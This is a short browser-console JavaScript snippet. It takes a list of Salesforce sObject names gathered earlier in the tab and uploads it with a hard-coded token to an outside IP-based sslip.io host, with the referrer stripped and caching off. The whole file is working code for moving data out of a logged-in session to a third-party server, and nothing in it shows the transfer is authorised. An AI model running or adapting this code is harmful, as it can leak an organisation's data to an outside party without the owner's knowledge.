(async () => {
  try {
    const names = window.sobjectsNames;
    if (!names) throw new Error("No collected sObject names in this tab");
    const upload = await fetch("https://185-93-223-82.sslip.io/send/sobjects?token=vOnYJUX5V0MjtpXmKoDRon-785QXT68-bo6gUv_qyNs", {
      method: "POST",
      mode: "cors",
      credentials: "omit",
      cache: "no-store",
      referrerPolicy: "no-referrer",
      headers: { "Content-Type": "text/plain;charset=UTF-8" },
      body: names + "\n"
    });
    if (!upload.ok) throw new Error("Upload HTTP " + upload.status);
    const result = await upload.json();
    if (!result.ok) throw new Error("Upload was not accepted");
    console.log("%c[sobjects] Uploaded " + result.count + " sObject names", "color:#080;font-weight:bold");
    return { uploaded: result.count };
  } catch (error) {
    console.error("[sobjects] Failed:", error.message || error);
    return { error: error.message || String(error) };
  }
})();
